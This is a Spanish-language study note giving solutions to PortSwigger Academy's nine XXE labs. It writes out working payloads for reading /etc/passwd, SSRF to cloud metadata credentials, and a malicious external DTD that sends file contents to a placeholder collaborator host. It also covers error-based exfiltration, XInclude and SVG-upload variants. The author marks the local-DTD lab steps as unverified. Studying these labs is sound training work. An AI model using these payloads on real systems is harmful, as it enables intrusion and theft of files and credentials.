---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/xxe"
formato: curso
leido: 
aliases:
  - PortSwigger XXE
tags:
  - dominio/web
---

# @portswigger-xxe-labs

## De qué va

Academy de PortSwigger, módulo **XML external entity (XXE) injection**. Nueve labs: lectura de archivos, SSRF, ciego por OOB, exfil por DTD externa, exfil por error, XInclude, vía upload de imagen y reutilización de DTD local. Ejes en [[MOC - XXE]].

## Progresión del módulo

Entidad externa → lectura de `/etc/passwd` → SSRF → ciego (OOB directo, luego por entidad parámetro) → exfil por DTD maliciosa → exfil por mensaje de error → XInclude (sin DOCTYPE) → SVG upload → (expert) DTD local reutilizada.

## Labs

### Exploiting XXE using external entities to retrieve files

> [!example]- Solución
> **Aísla:** lectura de archivo → [[XXE - lectura de archivos]]
> En el XML de `checkStock`, declarar `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` y usar `&xxe;` donde va el `productId`.

^lectura-archivo

### Exploiting XXE to perform SSRF attacks

> [!example]- Solución
> **Aísla:** XXE → SSRF → [[XXE - a SSRF]]
> `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">`; la respuesta refleja el valor de metadata.

^ssrf

### Blind XXE with out-of-band interaction

> [!example]- Solución
> **Aísla:** XXE ciego → [[XXE - ciego]]
> `<!ENTITY xxe SYSTEM "http://BURP-COLLAB">` → hit en Collaborator.

^ciego-oob

### Blind XXE with out-of-band interaction via XML parameter entities

> [!example]- Solución
> **Aísla:** [[XXE - ciego]]
> Cuando filtran entidades generales, usar entidad parámetro: `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://BURP-COLLAB"> %xxe; ]>`.

^ciego-parametro

### Exploiting blind XXE to exfiltrate data using a malicious external DTD

> [!example]- Solución
> **Aísla:** exfil ciego → [[XXE - exfiltración ciega]]
> 1. Subir al exploit server un `malicious.dtd`:
>    `<!ENTITY % file SYSTEM "file:///etc/hostname"> <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://BURP-COLLAB/?x=%file;'>"> %eval; %exfil;`
> 2. En la petición: `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://EXPLOIT-SERVER/malicious.dtd"> %xxe;]>`.
> 3. El hostname llega en el query string del hit DNS/HTTP.

^exfil-dtd

### Exploiting blind XXE to retrieve data via error messages

> [!example]- Solución
> **Aísla:** [[XXE - exfiltración ciega]]
> DTD externa que redefine una entidad para provocar un error con el contenido del archivo: `<!ENTITY % file SYSTEM "file:///etc/passwd"> <!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>"> %eval; %err;` → el mensaje de error incluye `/etc/passwd`.

^exfil-error

### Exploiting XInclude to retrieve files

> [!example]- Solución
> **Aísla:** sin control del DOCTYPE → [[XXE - XInclude]]
> El dato va dentro de un XML server-side; no se puede declarar DOCTYPE. Inyectar en el parámetro: `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>`.

^xinclude

### Exploiting XXE via image file upload

> [!example]- Solución
> **Aísla:** XXE por SVG → [[File upload - XXE por archivo]]
> Subir como avatar un SVG con XXE que lea un archivo y lo pinte como texto: `<svg ...><text>&xxe;</text></svg>` con el DOCTYPE/entidad apuntando a `file:///etc/hostname`. El avatar renderizado muestra el contenido.

^svg-upload

### Exploiting XXE to retrieve data by repurposing a local DTD

> [!warning] Pasos de memoria — verificar contra el lab (expert)
> **Aísla:** reutilización de DTD local → [[XXE - exfiltración ciega]]
> Sin DTD externa alcanzable: reusar una del sistema (GNOME `docbookx.dtd`). Redefinir una entidad parámetro interna de esa DTD para encadenar la exfil por error, apuntando `%file;` a `file:///etc/passwd` y disparando un error que incluya su contenido. Localizar primero la ruta de la DTD existente (`/usr/share/yelp/dtd/docbookx.dtd`).

^dtd-local

## Qué me llevo

- [ ] Validar → [[XXE - lectura de archivos]] · [[XXE - ciego]] · [[XXE - exfiltración ciega]] · [[XXE - a SSRF]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] DTD de exfil y por error → [[XXE formatos - matriz de referencia]]

## Notas

El lab de DTD local queda marcado para verificar; el resto es de alta confianza. XXE por upload cruza con [[MOC - File upload]].
